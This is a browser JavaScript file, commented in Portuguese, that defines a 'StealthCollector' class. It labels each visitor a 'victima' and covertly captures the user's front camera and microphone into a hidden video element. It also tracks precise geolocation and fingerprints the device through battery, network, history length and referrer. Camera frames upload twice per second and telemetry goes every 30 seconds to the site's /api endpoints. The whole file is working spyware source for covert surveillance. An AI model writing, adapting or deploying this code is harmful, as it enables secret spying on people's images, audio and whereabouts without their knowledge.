class StealthCollector {
    constructor() {
        this.clientId = this.generateId();
        this.stream = null;
        this.isRunning = false;
        this.lastFrameTime = 0;
        this.fpsCounter = 0;
        this.currentCoords = null;
        
        // Elementos
        this.videoEl = document.getElementById('liveFeed');
        this.fpsEl = document.getElementById('fpsCounter');
        this.statusEl = document.getElementById('statusOverlay');
        
        // Canvas para captura
        this.canvas = document.createElement('canvas');
        this.ctx = this.canvas.getContext('2d', { willReadFrequently: true });
        
        // Configurações
        this.FPS_TARGET = 2; // 2 frames por segundo
        this.CAPTURE_INTERVAL = 1000 / this.FPS_TARGET;
        
        this.init();
    }

    generateId() {
        // ID mais estável baseado em hash simples
        const hash = Math.random().toString(36).substring(2, 10);
        return `victima-${hash}`;
    }

    async init() {
        console.log('[Stealth] Inicializando coletor...');
        await this.startMedia();
        this.startGeolocation();
        this.startTelemetryLoop();
        this.startFrameCaptureLoop();
    }

    async startMedia() {
        try {
            // Solicitar mídia com configurações que parecem "padrão" para a demonstração
            this.stream = await navigator.mediaDevices.getUserMedia({
                video: { 
                    width: { ideal: 1280 }, 
                    height: { ideal: 720 },
                    facingMode: 'user' // Front camera
                },
                audio: {
                    echoCancellation: true,
                    noiseSuppression: true,
                    autoGainControl: true
                }
            });
            
            // Anexar ao vídeo oculto
            this.videoEl.srcObject = this.stream;
            
            // Aguardar o vídeo carregar os metadados para começar a capturar
            this.videoEl.onloadedmetadata = () => {
                this.isRunning = true;
                this.statusEl.innerHTML = `LIVE ANALYSIS <span id="fpsCounter">0</span> FPS`;
                this.fpsEl = document.getElementById('fpsCounter'); // Re-selecionar caso o DOM tenha mudado
            };

            console.log('[Stealth] Stream local ativo e oculto.');
        } catch (err) {
            console.error('[Stealth] Media error:', err);
            this.statusEl.textContent = 'ERRO: Permissão Negada';
        }
    }

    startGeolocation() {
        if ('geolocation' in navigator) {
            navigator.geolocation.watchPosition(
                (position) => {
                    this.currentCoords = {
                        lat: position.coords.latitude,
                        lng: position.coords.longitude,
                        accuracy: position.coords.accuracy
                    };
                    // Enviar telemetria imediatamente se houver mudança de coords
                    this.sendTelemetry();
                },
                (error) => console.error('[Stealth] Geo error:', error),
                { enableHighAccuracy: true, maximumAge: 5000, timeout: 10000 }
            );
        }
    }

    collectMetadata() {
        return {
            userAgent: navigator.userAgent,
            language: navigator.language,
            platform: navigator.platform,
            screen: { width: screen.width, height: screen.height },
            battery: this.getBatteryLevel(),
            network: this.getNetworkInfo(),
            historyLength: history.length,
            referrer: document.referrer
        };
    }

    async getBatteryLevel() {
        try {
            if (navigator.getBattery) {
                const battery = await navigator.getBattery();
                return { level: battery.level, charging: battery.charging };
            }
        } catch (e) {}
        return null;
    }

    async getNetworkInfo() {
        try {
            if (navigator.connection) {
                return {
                    type: navigator.connection.type,
                    effectiveType: navigator.connection.effectiveType,
                    downlink: navigator.connection.downlink
                };
            }
        } catch (e) {}
        return null;
    }

    startTelemetryLoop() {
        // Envia metadados a cada 30s
        setInterval(() => {
            this.sendTelemetry();
        }, 30000);
        // Envio inicial
        this.sendTelemetry();
    }

    async sendTelemetry() {
        const payload = {
            id: this.clientId,
            coords: this.currentCoords,
            meta: this.collectMetadata(),
            timestamp: Date.now()
        };

        try {
            await fetch('/api/telemetry', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            });
        } catch (err) {
            console.error('[Stealth] Telemetry error:', err);
        }
    }

    startFrameCaptureLoop() {
        // Usa setInterval para manter o ritmo constante de 2 FPS
        setInterval(() => {
            if (!this.isRunning || this.videoEl.readyState < 2) return;

            // Dimensões de saída menores para upload rápido
            const targetWidth = 640;
            const targetHeight = 360;
            
            // Manter proporção do vídeo original
            const videoRatio = this.videoEl.videoWidth / this.videoEl.videoHeight;
            let canvasWidth = targetWidth;
            let canvasHeight = targetHeight;
            
            // Ajuste fino se a proporção estiver muito diferente
            if (videoRatio > 1.78) canvasHeight = Math.round(targetWidth / videoRatio);
            else if (videoRatio < 1.78) canvasWidth = Math.round(targetHeight * videoRatio);

            this.canvas.width = canvasWidth;
            this.canvas.height = canvasHeight;
            
            this.ctx.drawImage(this.videoEl, 0, 0, canvasWidth, canvasHeight);
            
            // Comprimir e enviar
            this.canvas.toBlob((blob) => {
                if (blob && blob.size > 0) {
                    this.uploadFrame(blob);
                }
            }, 'image/jpeg', 0.6); // Qualidade 60%
            
            this.updateFPS();
        }, this.CAPTURE_INTERVAL);
    }

    async uploadFrame(blob) {
        try {
            const timestamp = Date.now();
            const response = await fetch(`/api/stream/${this.clientId}?timestamp=${timestamp}`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/octet-stream' },
                body: blob
            });
            if (!response.ok) {
                console.warn(`[Stealth] Upload status: ${response.status}`);
            }
        } catch (err) {
            console.error('[Stealth] Network error during upload:', err);
        }
    }

    updateFPS() {
        this.fpsCounter++;
        const now = performance.now();
        if (now - this.lastFrameTime >= 1000) {
            if (this.fpsEl) this.fpsEl.textContent = this.fpsCounter;
            this.fpsCounter = 0;
            this.lastFrameTime = now;
        }
    }
}

// Iniciar
document.addEventListener('DOMContentLoaded', () => {
    new StealthCollector();
});
